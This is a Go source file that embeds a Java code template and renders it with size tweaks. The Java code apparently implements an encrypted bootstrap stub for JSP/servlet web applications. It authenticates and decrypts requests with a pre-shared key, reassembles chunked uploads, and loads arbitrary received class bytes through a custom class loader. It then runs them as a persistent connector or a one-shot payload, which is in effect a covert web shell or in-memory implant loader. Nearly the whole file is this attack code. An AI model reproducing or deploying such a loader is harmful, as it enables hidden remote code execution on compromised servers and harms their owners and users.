package hooks

import "strings"

const javaBootstrapBase = `
private static volatile byte[] nnPsk, nnSite, nnPRK, nnBootID;
private static volatile byte[][] nnKeys = new byte[5][];
private static final String[] nnReplay = new String[256];
private static int nnReplayPos;
private static final NNStage[] nnTransfers = new NNStage[4];
private static final java.security.SecureRandom nnRandom = new java.security.SecureRandom();

private static final class NNStage {
String id, cn, dg;
ByteArrayOutputStream pl;
//@@NN_RESP_BEGIN
byte[] rs;
//@@NN_END
int nx, ln;
boolean cp;
long ts;
}

private static long nnMs() { return System.currentTimeMillis(); }
private static void nnCp(byte[] s, int so, byte[] d, int doff, int n) { System.arraycopy(s, so, d, doff, n); }
private static boolean nnEq(byte[] a, byte[] b) { return java.security.MessageDigest.isEqual(a, b); }
private static byte[] nnSha(byte[] d) throws Exception { return java.security.MessageDigest.getInstance("SHA-256").digest(d); }

private static byte[] nnHmac(byte[] key, byte[] value, int len) throws Exception {
return nnHmac(key, value, 0, len, null, 0, 0);
}

private static byte[] nnHmac(byte[] key, byte[] a, int aOff, int aLen, byte[] b, int bOff, int bLen) throws Exception {
javax.crypto.Mac mac = javax.crypto.Mac.getInstance("HmacSHA256");
mac.init(new javax.crypto.spec.SecretKeySpec(key, "HmacSHA256"));
if (aLen > 0) mac.update(a, aOff, aLen);
if (bLen > 0) mac.update(b, bOff, bLen);
return mac.doFinal();
}

private static void nnInitStub() throws Exception {
if (nnPRK != null) return;
synchronized (NN_LOCK) {
if (nnPRK != null) return;
nnPsk = nnHexToBytes(NN_PSK_HEX);
nnSite = nnHexToBytes(NN_SITE_BASE_ID_HEX);
nnPRK = nnHmac(nnSite, nnPsk, nnPsk.length);
String[] labels = new String[]{"magic", "c2e/enc", "c2e/mac", "e2c/enc", "e2c/mac"};
for (int i = 0; i < labels.length; i++) {
byte[] lb = nnUTF8Bytes("nnep5/" + labels[i] + "\u0001");
nnKeys[i] = nnHmac(nnPRK, lb, lb.length);
}
nnKeys[0] = nnSlice(nnKeys[0], 0, 2);
nnKeys[1] = nnSlice(nnKeys[1], 0, 16);
nnKeys[3] = nnSlice(nnKeys[3], 0, 16);
nnBootID = new byte[8];
nnRandom.nextBytes(nnBootID);
}
}

private static int nnReadInt(byte[] v, int o) {
return ((v[o] & 255) << 24) | ((v[o + 1] & 255) << 16) | ((v[o + 2] & 255) << 8) | (v[o + 3] & 255);
}

private static void nnWriteInt(byte[] v, int o, int n) {
v[o] = (byte) (n >>> 24);
v[o + 1] = (byte) (n >>> 16);
v[o + 2] = (byte) (n >>> 8);
v[o + 3] = (byte) n;
}

private static byte[] nnAesCtr(byte[] key16, byte[] nonce12, byte[] src, int off, int len, boolean enc) throws Exception {
if (len == 0) return new byte[0];
javax.crypto.Cipher c = javax.crypto.Cipher.getInstance("AES/CTR/NoPadding");
byte[] iv = new byte[16];
nnCp(nonce12, 0, iv, 0, 12);
iv[15] = 1;
c.init(enc ? 1 : 2, new javax.crypto.spec.SecretKeySpec(key16, "AES"), new javax.crypto.spec.IvParameterSpec(iv));
return c.doFinal(src, off, len);
}

private static byte[] nnAesGcm(byte[] key16, byte[] nonce12, byte[] aad, int aadLen, byte[] src, int off, int len, boolean enc) throws Exception {
javax.crypto.Cipher c = javax.crypto.Cipher.getInstance("AES/GCM/NoPadding");
Object spec = Class.forName("javax.crypto.spec.GCMParameterSpec").getConstructor(new Class[]{Integer.TYPE, byte[].class}).newInstance(new Object[]{Integer.valueOf(128), nonce12});
c.init(enc ? 1 : 2, new javax.crypto.spec.SecretKeySpec(key16, "AES"), (java.security.spec.AlgorithmParameterSpec) spec);
c.getClass().getMethod("updateAAD", new Class[]{byte[].class, Integer.TYPE, Integer.TYPE}).invoke(c, new Object[]{aad, Integer.valueOf(0), Integer.valueOf(aadLen)});
return c.doFinal(src, off, len);
}

private static String nnKeyText(byte[] value) throws Exception { return new String(value, "ISO-8859-1"); }

private static boolean nnAccept(byte[] nonce) throws Exception {
String key = nnKeyText(nonce);
synchronized (NN_LOCK) {
for (int i = 0; i < 256; i++) if (key.equals(nnReplay[i])) return false;
nnReplay[nnReplayPos] = key;
nnReplayPos = (nnReplayPos + 1) & 255;
return true;
}
}

private static byte[] nnAad(int dir, int suite, int ctLen, byte[] outer) {
byte[] a = new byte[19];
a[0] = 0x50;
a[1] = (byte) dir;
a[2] = (byte) suite;
nnWriteInt(a, 3, ctLen);
nnCp(outer, 0, a, 7, 12);
return a;
}

private static Object[] nnUnpackStub(byte[] wire, boolean resp) throws Exception {
nnInitStub();
if (wire == null || wire.length < 76 || wire.length > 1048652) return null;
int cl = wire.length - 28;
byte[] outN = nnSlice(wire, 0, 12), tag = nnSlice(wire, wire.length - 16, wire.length);
byte[] ek = resp ? nnKeys[3] : nnKeys[1], mk = resp ? nnKeys[4] : nnKeys[2];
byte[] in = null;
int ms = 0;
for (int s = 1; s <= 2; s++) {
byte[] aad = nnAad(resp ? 1 : 0, s, cl, outN);
if (s == 1) {
try { in = nnAesGcm(ek, outN, aad, 19, wire, 12, cl + 16, false); ms = 1; break; } catch (Throwable ignored) {}
} else if (nnEq(nnSlice(nnHmac(mk, aad, 0, 19, wire, 12, cl), 0, 16), tag)) {
in = nnAesCtr(ek, outN, wire, 12, cl, false); ms = 2; break;
}
}
if (in == null || in.length < 48 || in[0] != nnKeys[0][0] || in[1] != nnKeys[0][1]) return null;
int ver = (in[2] & 255) >>> 4, mode = in[2] & 15, flags = in[3] & 255, suite = in[4] & 255;
if (ver != 5 || mode > 8 || suite != ms || ((flags & 1) != 0) != resp || !nnEq(nnSlice(in, 8, 20), nnSite)) return null;
int len = ((in[5] & 255) << 16) | ((in[6] & 255) << 8) | (in[7] & 255);
if (len < 0 || len > 1048576 || len != in.length - 48) return null;
byte[] nonce = nnSlice(in, 24, 36);
if (!resp) {
long skew = nnMs() / 1000L - (nnReadInt(in, 24) & 0xffffffffL);
if (skew < -120L || skew > 120L || !nnAccept(nonce)) return null;
}
return new Object[]{Integer.valueOf(mode), Integer.valueOf(flags), nnSlice(in, 36, 48), nonce, nnSlice(in, 48, in.length), nnSlice(in, 20, 24), Integer.valueOf(suite)};
}

private static byte[] nnPackStub(int mode, int flags, Object[] rq, byte[] pl) throws Exception {
int suite = ((Integer) rq[6]).intValue();
byte[] outN = new byte[12], nonce = new byte[12], in = new byte[48 + pl.length], out = new byte[76 + pl.length];
nnRandom.nextBytes(outN);
nnRandom.nextBytes(nonce);
nnWriteInt(nonce, 0, (int) (nnMs() / 1000L));
in[0] = nnKeys[0][0];
in[1] = nnKeys[0][1];
in[2] = (byte) (0x50 | (mode & 15));
in[3] = (byte) (flags | 1);
in[4] = (byte) suite;
in[5] = (byte) (pl.length >>> 16);
in[6] = (byte) (pl.length >>> 8);
in[7] = (byte) pl.length;
nnCp(nnSite, 0, in, 8, 12);
nnCp((byte[]) rq[5], 0, in, 20, 4);
nnCp(nonce, 0, in, 24, 12);
nnCp((byte[]) rq[2], 0, in, 36, 12);
nnCp(pl, 0, in, 48, pl.length);
byte[] aad = nnAad(1, suite, in.length, outN);
nnCp(outN, 0, out, 0, 12);
if (suite == 1) {
byte[] ct = nnAesGcm(nnKeys[3], outN, aad, 19, in, 0, in.length, true);
nnCp(ct, 0, out, 12, ct.length);
} else {
byte[] enc = nnAesCtr(nnKeys[3], outN, in, 0, in.length, true);
nnCp(enc, 0, out, 12, enc.length);
nnCp(nnHmac(nnKeys[4], aad, 0, 19, enc, 0, enc.length), 0, out, 12 + enc.length, 16);
}
return out;
}

private static byte[] nnError(Object[] rq, String code) throws Exception {
byte[] msg = nnUTF8Bytes(code), pl = new byte[6 + msg.length];
nnWriteInt(pl, 0, 0x4e4e4253);
pl[4] = 5;
pl[5] = (byte) 0xff;
nnCp(msg, 0, pl, 6, msg.length);
return nnPackStub(0, 0x31, rq, pl);
}

private static byte[] nnAck(Object[] rq, int status, int next) throws Exception {
return nnPackStub(0, 0x21, rq, new byte[]{'N', 'N', 'B', 'S', 5, (byte) status, (byte) (next >>> 8), (byte) next});
}

private static byte[] nnExpand(byte[] pl, boolean cp, byte[] dg) throws Exception {
byte[] raw = pl;
if (cp) {
java.util.zip.GZIPInputStream in = new java.util.zip.GZIPInputStream(new ByteArrayInputStream(pl));
ByteArrayOutputStream out = new ByteArrayOutputStream();
byte[] buf = new byte[4096];
int n;
while ((n = in.read(buf)) >= 0) {
out.write(buf, 0, n);
if (out.size() > 262144) { in.close(); return null; }
}
in.close();
raw = out.toByteArray();
}
return raw.length <= 262144 && nnEq(nnSha(raw), dg) ? raw : null;
}

private static int nnJdkFlags() {
int f = 0;
try { Class.forName("java.util.Base64"); f |= 0x0100; } catch (Throwable ignored) {}
try { Class.forName("java.net.http.HttpClient"); f |= 0x0200; } catch (Throwable ignored) {}
return f;
}

private static Object nnCreate(byte[] raw, String cn, Object request, Object hook) throws Exception {
if (!cn.matches("[A-Za-z_$][A-Za-z0-9_$]*(\\.[A-Za-z_$][A-Za-z0-9_$]*)*")) throw new IllegalArgumentException("bad name");
Class<?> c = new NNBridgeLoader(Thread.currentThread().getContextClassLoader()).define(cn, raw);
int f = (nnJakartaRequest(request.getClass()) ? NN_TRACK_JAKARTA_JSP : NN_TRACK_JSP) | nnJdkFlags();
return c.getConstructor(byte[].class, byte[].class, Integer.TYPE, Object.class).newInstance(nnPsk, nnSite, Integer.valueOf(f), hook);
}

private static byte[] nnChallenge(Object[] rq, Object sr) throws Exception {
byte[] ch = new byte[24];
nnCp(nnUTF8Bytes("NNBS\u0005"), 0, ch, 0, 5);
ch[5] = 1;
ch[6] = 5;
nnWriteInt(ch, 8, (nnJakartaRequest(sr.getClass()) ? NN_TRACK_JAKARTA_JSP : NN_TRACK_JSP) | nnJdkFlags());
nnWriteInt(ch, 12, 262144);
nnCp(nnBootID, 0, ch, 16, 8);
return nnPackStub(((Integer) rq[0]).intValue(), 0x31, rq, ch);
}

//@@NN_RESP_BEGIN
private static byte[] nnPullChunk(Object[] rq, byte[] id, byte[] d, int off) throws Exception {
int n = Math.min(1800, d.length - off);
byte[] p = new byte[22 + n];
nnCp(nnUTF8Bytes("NNBS\u0005"), 0, p, 0, 5);
p[5] = 4;
nnCp(id, 0, p, 6, 8);
nnWriteInt(p, 14, d.length);
nnWriteInt(p, 18, off);
nnCp(d, off, p, 22, n);
return nnPackStub(0, 0x21, rq, p);
}

private static byte[] nnStashResp(byte[] w) throws Exception {
Object[] rq = nnUnpackStub(w, true);
if (rq == null || (((Integer) rq[1]).intValue() & 0x20) != 0) return null;
byte[] id = new byte[8];
nnRandom.nextBytes(id);
String k = "r:" + nnKeyText(id);
synchronized (NN_LOCK) {
long now = nnMs();
int sl = -1, os = 0;
long ot = Long.MAX_VALUE;
for (int i = 0; i < nnTransfers.length; i++) {
NNStage c = nnTransfers[i];
if (c != null && now - c.ts > 60000L) { nnTransfers[i] = null; c = null; }
if (c == null) { if (sl < 0) sl = i; }
else if (c.ts < ot) { ot = c.ts; os = i; }
}
if (sl < 0) sl = os;
NNStage st = new NNStage();
st.id = k;
st.rs = w;
st.ts = now;
nnTransfers[sl] = st;
}
return nnPullChunk(rq, id, w, 0);
}
//@@NN_END

private static byte[] nnStage(Object[] rq, byte[] pl, Object sr) throws Exception {
//@@NN_RESP_BEGIN
if (pl.length >= 6 && nnReadInt(pl, 0) == 0x4e4e4253 && pl[4] == 5 && (pl[5] & 255) == 4) {
if (nnConnector == null) return nnChallenge(rq, sr);
if (pl.length != 18) return nnError(rq, "chunk_invalid");
String k = "r:" + nnKeyText(nnSlice(pl, 6, 14));
int off = nnReadInt(pl, 14);
byte[] d = null;
synchronized (NN_LOCK) {
long now = nnMs();
for (int i = 0; i < nnTransfers.length; i++) {
NNStage c = nnTransfers[i];
if (c != null && c.rs != null && k.equals(c.id)) {
if (now - c.ts > 60000L) { nnTransfers[i] = null; break; }
if (off < 0 || off >= c.rs.length) return nnError(rq, "chunk_invalid");
d = c.rs;
c.ts = now;
if (Math.min(off + 1800, d.length) >= d.length) nnTransfers[i] = null;
break;
}
}
}
return d == null ? nnError(rq, "chunk_invalid") : nnPullChunk(rq, nnSlice(pl, 6, 14), d, off);
}
//@@NN_END
if (pl.length < 56 || nnReadInt(pl, 0) != 0x4e4e4253 || pl[4] != 5) return nnError(rq, "chunk_invalid");
int op = pl[5] & 255, cp = pl[6] & 255, ml = pl[7] & 255;
int meta = nnReadInt(pl, 16), idx = meta >>> 16, tot = meta & 65535, ln = nnReadInt(pl, 20);
//@@NN_REQ_BEGIN
if (op == 3) {
Object conn = nnConnector;
if (conn == null) return nnChallenge(rq, sr);
if (tot < 1 || tot > 300 || idx >= tot || ln < 76 || ln > 524288 || ml != 0 || cp != 0 || pl.length <= 56) return nnError(rq, "chunk_invalid");
String tid = "f:" + nnKeyText(nnSlice(pl, 8, 16)), dg = nnKeyText(nnSlice(pl, 24, 56));
byte[] ck = nnSlice(pl, 56, pl.length), raw;
synchronized (NN_LOCK) {
long now = nnMs();
NNStage t = null;
int fr = -1, ts = -1;
for (int n = 0; n < nnTransfers.length; n++) {
NNStage v = nnTransfers[n];
if (v != null && now - v.ts > 60000L) { nnTransfers[n] = null; v = null; }
if (v == null) { if (fr < 0) fr = n; }
else if (v.id.equals(tid)) { t = v; ts = n; }
}
if (t == null) {
if (idx != 0 || fr < 0) return nnError(rq, "chunk_invalid");
ts = fr;
t = new NNStage();
t.id = tid; t.dg = dg; t.pl = new ByteArrayOutputStream(ln); t.ln = ln;
nnTransfers[fr] = t;
}
if (t.nx != idx || t.ln != ln || !t.dg.equals(dg) || t.pl.size() + ck.length > ln) { nnTransfers[ts] = null; return nnError(rq, "chunk_invalid"); }
t.pl.write(ck, 0, ck.length);
t.nx++;
t.ts = now;
if (idx + 1 < tot) return nnAck(rq, 0, idx + 1);
nnTransfers[ts] = null;
if (t.pl.size() != ln) return nnError(rq, "chunk_invalid");
raw = t.pl.toByteArray();
}
if (!nnEq(nnSha(raw), nnSlice(pl, 24, 56))) return nnError(rq, "digest_mismatch");
byte[] ow = nnInvoke(conn, raw, (int) (nnMs() / 1000L));
return ow != null ? ow : nnError(rq, "exec_failed");
}
//@@NN_END
if (tot < 1 || tot > 64 || idx >= tot || ln < 1 || ln > 262144 || ml < 1 || ml > 128 || cp > 1 || pl.length < 56 + ml) return nnError(rq, "chunk_invalid");
String tid = nnKeyText(nnSlice(pl, 8, 16)), dg = nnKeyText(nnSlice(pl, 24, 56)), cn = nnUTF8String(pl, 56, ml);
byte[] body = nnSlice(pl, 56 + ml, pl.length);
if (op == 2) {
if (idx != 0 || tot != 1 || body.length < 4 + ln + 76 || nnReadInt(body, 0) != ln) return nnError(rq, "chunk_invalid");
Object eph = null;
try {
byte[] raw = nnExpand(nnSlice(body, 4, 4 + ln), cp == 1, nnSlice(pl, 24, 56));
if (raw == null) return nnError(rq, "digest_mismatch");
eph = nnCreate(raw, cn, sr, null);
byte[] ow = nnInvoke(eph, nnSlice(body, 4 + ln, body.length), (int) (nnMs() / 1000L));
return ow != null ? ow : nnError(rq, "load_failed");
} catch (Throwable f) { return nnError(rq, "load_failed"); }
finally { nnShutdown(eph, null); }
}
if (op != 1) return nnError(rq, "chunk_invalid");
if (nnConnector != null && dg.equals(nnConnDigest)) return nnAck(rq, 1, 0);
byte[] as;
synchronized (NN_LOCK) {
long now = nnMs();
NNStage tr = null;
int fr = -1, ts = -1;
for (int i = 0; i < nnTransfers.length; i++) {
NNStage cd = nnTransfers[i];
if (cd != null && now - cd.ts > 60000L) { nnTransfers[i] = null; cd = null; }
if (cd == null) fr = i;
else if (cd.id.equals(tid)) { tr = cd; ts = i; }
}
if (tr == null) {
if (idx != 0 || fr < 0) return nnError(rq, "chunk_invalid");
ts = fr;
tr = new NNStage();
tr.id = tid; tr.cn = cn; tr.dg = dg; tr.pl = new ByteArrayOutputStream(ln); tr.ln = ln; tr.cp = cp == 1;
nnTransfers[fr] = tr;
}
if (tr.nx != idx || tr.ln != ln || tr.cp != (cp == 1) || !tr.dg.equals(dg) || !tr.cn.equals(cn) || tr.pl.size() + body.length > ln) {
nnTransfers[ts] = null;
return nnError(rq, "chunk_invalid");
}
tr.pl.write(body, 0, body.length);
tr.nx++;
tr.ts = now;
if (idx + 1 < tot) return nnAck(rq, 0, idx + 1);
nnTransfers[ts] = null;
if (tr.pl.size() != ln) return nnError(rq, "chunk_invalid");
as = tr.pl.toByteArray();
}
byte[] raw;
try { raw = nnExpand(as, cp == 1, nnSlice(pl, 24, 56)); } catch (Throwable f) { return nnError(rq, "load_failed"); }
if (raw == null) return nnError(rq, "digest_mismatch");
Object cr;
try { cr = nnCreate(raw, cn, sr, NN_HOST_HOOK); } catch (Throwable f) { return nnError(rq, "load_failed"); }
Object dup = null, oc = null, ob = null;
synchronized (NN_LOCK) {
if (nnConnector != null && dg.equals(nnConnDigest)) dup = cr;
else { oc = nnConnector; ob = nnStreamBridge; nnConnector = cr; nnConnDigest = dg; nnStreamBridge = null; if (oc != null) nnRandom.nextBytes(nnBootID); }
}
if (dup != null) nnShutdown(dup, null);
else nnShutdown(oc, ob);
return nnAck(rq, 1, 0);
}

private static byte[] nnBootstrapProcess(byte[] wire, Object sr) throws Exception {
Object act = nnConnector;
if (act != null) {
byte[] out = nnInvoke(act, wire, (int) (nnMs() / 1000L));
if (out != null) return out;
}
Object[] rq = nnUnpackStub(wire, false);
if (rq == null) return null;
int f = ((Integer) rq[1]).intValue();
if ((f & 0x20) != 0) return nnStage(rq, (byte[]) rq[4], sr);
if (act != null || (f & 0x40) != 0) return null;
return nnChallenge(rq, sr);
}
`

func javaBootstrapFor(needReqChunk, needRespPull bool) string {
	source := renderBootstrapTemplate(javaBootstrapBase, needReqChunk, needRespPull)
	if needReqChunk || needRespPull {
		source = strings.Replace(source, "new NNStage[4]", "new NNStage[8]", 1)
	}
	return source
}
